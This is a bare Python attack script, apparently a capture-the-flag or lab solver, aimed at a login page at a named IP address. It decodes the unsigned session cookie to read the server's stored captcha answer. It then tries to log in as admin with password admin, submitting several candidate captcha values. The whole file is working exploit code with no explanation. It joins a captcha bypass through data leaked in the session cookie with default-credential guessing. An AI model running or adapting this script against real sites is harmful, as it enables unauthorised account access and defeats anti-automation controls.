import base64, json, re, requests
T="http://hardtest.51.79.220.125.nip.io"
s=requests.Session()
s.get(T+"/captcha.png", timeout=10)
ck=s.cookies.get("session")
payload=ck.split(".")[0]; payload+="="*(-len(payload)%4)
cid=json.loads(base64.urlsafe_b64decode(payload))["captcha_id"]
print("captcha_id:", cid)
for val in (cid, ck, cid[:5], "UKHAD"):
    r=s.post(T+"/login", data={"username":"admin","password":"admin","captcha":val}, timeout=10, allow_redirects=False)
    msg=re.search(r'class="alert[^"]*">([^<]*)', r.text)
    print(f"captcha={val[:24]!r:28} -> {r.status_code} {msg.group(1) if msg else ''} loc={r.headers.get('Location')}")
